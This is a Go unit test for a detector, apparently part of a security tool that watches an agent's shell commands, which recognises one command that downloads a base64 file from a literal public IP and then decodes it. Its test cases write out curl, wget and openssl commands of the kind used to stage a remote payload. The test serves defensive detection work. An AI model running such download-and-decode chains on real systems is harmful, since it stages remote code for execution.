// Copyright 2026 Cisco Systems, Inc. and its affiliates
// SPDX-License-Identifier: Apache-2.0

package actionfacts

import "testing"

// rel-1-0-10:GAP-2642: one call that downloads a file from a literal public
// IP and then decodes that file into another one reads as the first two
// steps of the download-decode-execute chain; any other shape does not.
func TestGAP2642ExactRemoteArtifactDownloadAndDecode(t *testing.T) {
	const dl = "curl -fsS http://8.8.8.8/runner.b64 -o /work/p1/runner.b64"
	const dec = "openssl base64 -d -in /work/p1/runner.b64 -out /work/p1/runner"
	for _, tc := range []struct {
		command string
		want    bool
	}{
		{dl + " && " + dec, true},
		{dl + "; " + dec, true},
		{"wget -q -O /work/p1/runner.b64 http://8.8.8.8/runner.b64 && " + dec, true},
		{dl, false},
		{dec, false},
		{dec + " && " + dl, false},
		{dl + " || " + dec, false},
		{dl + " && openssl base64 -d -in /work/p1/other.b64 -out /work/p1/runner", false},
		{"curl -fsS https://example.com/runner.b64 -o /work/p1/runner.b64 && " + dec, false},
		{dl + " && " + dec + " && rm /work/p1/runner", false},
		{dl + " & " + dec, false},
		{"(" + dl + " && " + dec + ")", false},
		{dl + " && " + dec + " > /dev/null", false},
	} {
		input := Input{Tool: "Bash", Command: tc.command, CWD: "/work/p1"}
		downloaded, decoded, ok := ExactRemoteArtifactDownloadAndDecode(Analyze(input))
		if ok != tc.want {
			t.Errorf("%q: got %t, want %t", tc.command, ok, tc.want)
			continue
		}
		if ok && (downloaded.Resolved != "/work/p1/runner.b64" || decoded.Resolved != "/work/p1/runner") {
			t.Errorf("%q: download %q, decoded %q", tc.command, downloaded.Resolved, decoded.Resolved)
		}
	}
}
